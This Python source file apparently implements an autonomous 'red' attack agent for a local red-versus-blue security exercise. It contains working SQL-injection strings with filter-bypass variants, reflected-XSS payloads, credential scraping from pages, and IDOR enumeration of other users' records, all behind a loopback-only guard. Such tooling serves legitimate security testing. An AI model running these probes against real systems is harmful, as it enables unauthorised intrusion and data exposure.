"""Red agent: autonomous recon and exploitation of a LOCAL test target.

Hard-scoped to loopback by `guard.assert_local_target`. Payloads are the standard
textbook probes (boolean SQLi, reflected-XSS markers, ID enumeration) and every
finding carries concrete evidence plus a reproduction command.
"""
from __future__ import annotations

import asyncio
import re
import secrets
import time
from html.parser import HTMLParser

import requests

from pathlib import Path

from . import config, evidence, events
from .base import AgentCore
from .guard import assert_local_target
from .protocol import Envelope, Out, new_case_id

UA = {"User-Agent": "RedAgent/1.0 (authorised local test)"}
TIMEOUT = 6

META = {
    "sqli": ("SQL injection", "critical", "CWE-89"),
    "xss": ("Reflected cross-site scripting", "medium", "CWE-79"),
    "idor": ("Broken object-level authorisation (IDOR)", "high", "CWE-639"),
}

SQLI_PRIMARY = "x%' OR '1'='1' --"
SQLI_VARIANTS = ["x%' oR '1'='1' --", "x%' OR 1=1 --", "x%'/**/OR/**/1=1--", "x%' OR 'a' LIKE 'a' --"]


def xss_payloads(nonce: str) -> tuple[str, list[str]]:
    primary = f"<script>alert('RB{nonce}')</script>"
    variants = [
        f"<img src=x onerror=alert('RB{nonce}')>",
        f"<svg onload=alert('RB{nonce}')>",
        f"<ScRiPt>alert('RB{nonce}')</ScRiPt>",
        f"<body onload=alert('RB{nonce}')>",
    ]
    return primary, variants


class _Page(HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.links: list[str] = []
        self.forms: list[dict] = []
        self._form: dict | None = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "a" and a.get("href"):
            self.links.append(a["href"])
        elif tag == "form":
            self._form = {
                "action": a.get("action") or "/",
                "method": (a.get("method") or "get").lower(),
                "inputs": [],
                "pw": [],  # inputs that take a secret (type=password or a password-ish name)
            }
        elif tag in ("input", "textarea") and self._form is not None and a.get("name"):
            name = a["name"]
            self._form["inputs"].append(name)
            if a.get("type") == "password" or "pass" in name.lower():
                self._form["pw"].append(name)

    def handle_endtag(self, tag):
        if tag == "form" and self._form is not None:
            self.forms.append(self._form)
            self._form = None


# --------------------------------------------------------------------- probes
# Generic signals, so the probes work whether the app answers in JSON or HTML.
_ROW_MARKERS = ("<li", "<tr", "<ul", "<ol", "<table")
_ERR = re.compile(r"(?i)unrecognized token|syntax error|database error|sql error|no such column|incomplete input")
_HIDDEN = re.compile(r"(?i)\b(?:INTERNAL|PRIVATE|SECRET|CONFIDENTIAL|RESTRICTED)[\w-]*")


def _result_size(resp: requests.Response) -> int | None:
    """How many records a listing endpoint returned - from a JSON count/list, or counted HTML rows."""
    try:
        data = resp.json()
        if isinstance(data, dict):
            if "count" in data:
                return int(data["count"])
            for v in data.values():
                if isinstance(v, list):
                    return len(v)
        if isinstance(data, list):
            return len(data)
    except Exception:
        pass
    body = resp.text
    if any(m in body for m in _ROW_MARKERS):
        return body.count("<li") + body.count("<tr")
    return None


def _hidden_records(resp: requests.Response) -> list[str]:
    seen: dict[str, None] = {}
    for m in _HIDDEN.finditer(resp.text):
        seen.setdefault(m.group(0), None)
    return list(seen)


def probe_sqli(s: requests.Session, base: str, path: str, param: str, payloads: list[str]):
    baseline = s.get(base + path, params={param: "zzqq-nomatch"}, headers=UA, timeout=TIMEOUT)
    base_n = _result_size(baseline)
    if base_n is None:
        return None
    leak = None
    err = s.get(base + path, params={param: "'"}, headers=UA, timeout=TIMEOUT)
    if err.status_code >= 500 and _ERR.search(err.text):
        leak = (_ERR.search(err.text).group(0))
    for p in payloads:
        r = s.get(base + path, params={param: p}, headers=UA, timeout=TIMEOUT)
        n = _result_size(r)
        if r.status_code == 200 and n is not None and n > base_n:
            hidden = _hidden_records(r)
            ev = f"boolean-based injection: {n} rows returned vs {base_n} for a non-matching term"
            if hidden:
                ev += f"; hidden records exposed: {', '.join(hidden)}"
            if leak:
                ev += f"; error probe leaked: {leak}"
            return {"payload": p, "evidence": ev}
    return None


def probe_xss(s: requests.Session, base: str, path: str, param: str, payloads: list[str]):
    for p in payloads:
        r = s.get(base + path, params={param: p}, headers=UA, timeout=TIMEOUT)
        if "text/html" in r.headers.get("Content-Type", "") and p in r.text:
            return {"payload": p, "evidence": "payload reflected unencoded in an HTML response (would execute in a browser)"}
    return None


# Common ways apps name the token in a login response and send it back on later requests.
_TOKEN_KEYS = ("access_token", "token", "jwt", "id_token", "session_token", "accesstoken", "session")
_OWNER_KEYS = ("owner", "author", "user", "username", "created_by", "user_id", "account")
_AUTH_STYLES = (
    ("Authorization: Bearer", lambda t: {"Authorization": f"Bearer {t}"}),
    ("X-Token", lambda t: {"X-Token": t}),
    ("Authorization", lambda t: {"Authorization": t}),
    ("X-Auth-Token", lambda t: {"X-Auth-Token": t}),
    ("X-Access-Token", lambda t: {"X-Access-Token": t}),
)


def _extract_token(resp: requests.Response) -> str | None:
    try:
        data = resp.json()
    except Exception:
        return None
    if not isinstance(data, dict):
        return None
    for key in _TOKEN_KEYS:
        for k, v in data.items():
            if k.lower() == key and isinstance(v, str) and v:
                return v
    return None


def login(s: requests.Session, base: str, creds: tuple[str, str], form: dict) -> str | None:
    """Sign in through whatever login form recon found, trying form-encoded then JSON bodies."""
    body = {form["user_field"]: creds[0], form["pw_field"]: creds[1]}
    for kw in ({"data": body}, {"json": body}):
        r = s.post(base + form["action"], headers=UA, timeout=TIMEOUT, **kw)
        if r.status_code == 200:
            tok = _extract_token(r)
            if tok:
                return tok
    return None


def _owner_value(resp: requests.Response):
    try:
        d = resp.json()
    except Exception:
        return None
    if not isinstance(d, dict):
        return None
    for key in _OWNER_KEYS:
        for k, v in d.items():
            if k.lower() == key and isinstance(v, (str, int)):
                return v
    return None


def _detect_auth_style(s: requests.Session, base: str, resource: str, token: str):
    """An object we own should load with the right auth header - use that to learn the header style."""
    for label, build in _AUTH_STYLES:
        r = s.get(f"{base}{resource}1", headers={**UA, **build(token)}, timeout=TIMEOUT)
        if r.status_code == 200 and _owner_value(r) is not None:
            return label, build
    return None, None


def probe_idor(s: requests.Session, base: str, creds: tuple[str, str], resource: str, form: dict):
    token = login(s, base, creds, form)
    if not token:
        return None
    label, build = _detect_auth_style(s, base, resource, token)
    if build is None:
        return None
    leaked = []
    for i in range(1, 13):
        r = s.get(f"{base}{resource}{i}", headers={**UA, **build(token)}, timeout=TIMEOUT)
        if r.status_code == 200:
            owner = _owner_value(r)
            if owner is not None and str(owner) != creds[0]:
                leaked.append((i, owner))
    if not leaked:
        return None
    ids = ", ".join(str(i) for i, _ in leaked)
    ex_id, ex_owner = leaked[0]
    ev = (f"authenticated as '{creds[0]}' but read {len(leaked)} objects owned by others via "
          f"{label} (ids {ids}); e.g. #{ex_id} owner={ex_owner}")
    return {"payload": f"GET {resource}{{1..12}} as {creds[0]} ({label})", "evidence": ev}


# ---------------------------------------------------------------------- agent
class RedAgent(AgentCore):
    role = "red"

    def __init__(self, work_dir: Path | None = None, credentials: tuple[tuple[str, str], ...] | None = None):
        self.work_dir = work_dir
        # Test accounts the engagement scope grants (like a real pentest). Red also uses any it finds.
        self.credentials = credentials if credentials is not None else tuple(config.SCOPE_CREDENTIALS)

    def _recon(self, s: requests.Session, base: str) -> dict:
        r = s.get(base + "/", headers=UA, timeout=TIMEOUT)
        page = _Page()
        page.feed(r.text)

        # A login form: a POST form with a password-ish field.
        login_form = None
        for f in page.forms:
            if f["method"] == "post" and f["pw"]:
                pw = f["pw"][0]
                user = next((n for n in f["inputs"] if n != pw), None)
                if user:
                    login_form = {"action": f["action"], "user_field": user, "pw_field": pw}
                    break

        # Credentials advertised on the page (some demo apps print a "demo account"), as a fallback.
        m = re.search(r"(?:demo|test)\s+account:?\s*(\w+)\s*/\s*([^<\s]+)", r.text, re.IGNORECASE)
        page_creds = (m.group(1), m.group(2)) if m else None

        # An object route: a link ending in a numeric id (e.g. /api/invoices/1, /api/v2/notes/2).
        resource = None
        for link in page.links:
            mm = re.match(r"^(/[\w/-]*/)(\d+)$", link)
            if mm:
                resource = mm.group(1)
                break

        get_params = [
            (f["action"], name) for f in page.forms if f["method"] == "get" for name in f["inputs"]
        ]
        creds = list(self.credentials)
        if page_creds and page_creds not in creds:
            creds.append(page_creds)
        return {"get_params": get_params, "creds": creds, "login_form": login_form, "resource": resource,
                "forms": len(page.forms), "links": len(page.links)}

    def scan(self, target: str) -> tuple[list[dict], dict]:
        base = assert_local_target(target)
        s = requests.Session()
        recon = self._recon(s, base)
        events.emit("status", "red", f"Recon: {recon['forms']} forms, {recon['links']} links, "
                    f"{len(recon['get_params'])} injectable parameters mapped")
        nonce = secrets.token_hex(3)
        xss_primary, _ = xss_payloads(nonce)
        findings: list[dict] = []

        def add(vuln, endpoint, param, hit, repro):
            fid = f"F-{len(findings) + 1}"
            title, sev, cwe = META[vuln]
            findings.append({
                "id": fid, "vuln_type": vuln, "title": title, "severity": sev, "cwe": cwe,
                "endpoint": endpoint, "param": param, "payload": hit["payload"],
                "evidence": hit["evidence"], "repro": repro, "nonce": nonce,
            })
            events.emit("status", "red", f"{fid} {title} on {endpoint} ({sev})")

        for path, param in recon["get_params"]:
            events.emit("status", "red", f"Probing {path}?{param}= for SQL injection and XSS")
            hit = probe_sqli(s, base, path, param, [SQLI_PRIMARY])
            if hit:
                add("sqli", path, param, hit,
                    f"curl -G '{base}{path}' --data-urlencode \"{param}={hit['payload']}\"")
            hit = probe_xss(s, base, path, param, [xss_primary])
            if hit:
                add("xss", path, param, hit,
                    f"curl -G '{base}{path}' --data-urlencode \"{param}={hit['payload']}\"")
        if recon["creds"] and recon["resource"] and recon["login_form"]:
            for cred in recon["creds"]:
                events.emit("status", "red", f"Logging in as {cred[0]} and enumerating {recon['resource']}N")
                hit = probe_idor(s, base, cred, recon["resource"], recon["login_form"])
                if hit:
                    add("idor", recon["resource"] + "{id}", "id", hit,
                        f"GET {base}{recon['resource']}3 with {cred[0]}'s token")
                    break
        return findings, recon

    def retest(self, target: str, findings: list[dict]) -> list[dict]:
        """Adaptive attacker: original payload first, then known bypass variants."""
        base = assert_local_target(target)
        s = requests.Session()
        recon = self._recon(s, base)
        results = []
        for f in findings:
            v, attempts, hit = f["vuln_type"], 0, None
            if v == "sqli":
                payloads = [f["payload"]] + [p for p in SQLI_VARIANTS if p != f["payload"]]
                attempts = len(payloads)
                hit = probe_sqli(s, base, f["endpoint"], f["param"], payloads)
            elif v == "xss":
                primary, variants = xss_payloads(f.get("nonce") or secrets.token_hex(3))
                payloads = [primary] + variants
                attempts = len(payloads)
                hit = probe_xss(s, base, f["endpoint"], f["param"], payloads)
            elif v == "idor" and recon["creds"] and recon["resource"] and recon["login_form"]:
                attempts = 12
                for cred in recon["creds"]:
                    hit = probe_idor(s, base, cred, recon["resource"], recon["login_form"])
                    if hit:
                        break
            results.append({
                "finding_id": f["id"], "vuln_type": v, "exploited": bool(hit), "attempts": attempts,
                "payload": hit["payload"] if hit else None,
                "evidence": hit["evidence"] if hit else f"{attempts} payload variants tried - none succeeded",
            })
            tag = "STILL EXPLOITABLE" if hit else "fixed"
            events.emit("status", "red", f"Retest {f['id']} ({v}): {tag}")
        return results

    async def handle(self, env: Envelope) -> list[Out]:
        if env.type == "scan_request":
            return await self._on_scan(env)
        if env.type == "retest_request":
            return await self._on_retest(env)
        return []

    async def _on_scan(self, env: Envelope) -> list[Out]:
        target = env.body.get("target") or config.TARGET_URL
        started = time.time()
        events.emit("status", "red", f"Scan requested by {env.requested_by}: {target}")
        findings, recon = await asyncio.to_thread(self.scan, target)
        evidence.save(env.case_id, "findings", findings, self.work_dir)
        body = {"target": target, "scan_started": started, "findings": findings,
                "recon": {k: recon[k] for k in ("forms", "links")}}
        out_env = Envelope(
            type="findings", case_id=env.case_id, frm="red", to="blue", round=0,
            body=evidence.redact(body), requested_by=env.requested_by,
        )
        lines = [f"- **{f['id']}** {f['title']} on `{f['endpoint']}` ({f['severity']})" for f in findings]
        summary = (f"Red here. Scanned `{target}` and exploited {len(findings)} issues "
                   f"(payloads and evidence kept in the local evidence store). Blue, please detect and fix:\n"
                   + "\n".join(lines))
        return [Out(out_env, ["blue"], summary, dashboard_body=body)]

    async def _on_retest(self, env: Envelope) -> list[Out]:
        target = env.body["target"]
        # The room message only names the findings; the payloads come from our own evidence store.
        stored = {f["id"]: f for f in evidence.load(env.case_id, "findings", [], self.work_dir)}
        findings = [{**f, **stored.get(f["id"], {})} for f in env.body["findings"]]
        events.emit("status", "red", f"Round {env.round}: retesting {len(findings)} findings after Blue's patches")
        results = await asyncio.to_thread(self.retest, target, findings)
        evidence.save(env.case_id, f"retest-r{env.round}", results, self.work_dir)
        body = {"target": target, "results": results}
        out_env = Envelope(
            type="retest_result", case_id=env.case_id, frm="red", to="referee", round=env.round,
            body=evidence.redact(body), requested_by=env.requested_by,
        )
        lines = [f"- **{r['finding_id']}** ({r['vuln_type']}): "
                 + ("STILL EXPLOITABLE (bypass recorded in the local evidence store)" if r["exploited"]
                    else "not exploitable")
                 for r in results]
        summary = f"Red here. Round {env.round} retest complete. Referee, your call:\n" + "\n".join(lines)
        return [Out(out_env, ["referee"], summary, dashboard_body=body)]


def make_scan_request(target: str, requested_by: str = "human") -> Envelope:
    return Envelope(type="scan_request", case_id=new_case_id(), frm="human", to="red",
                    body={"target": target}, requested_by=requested_by)
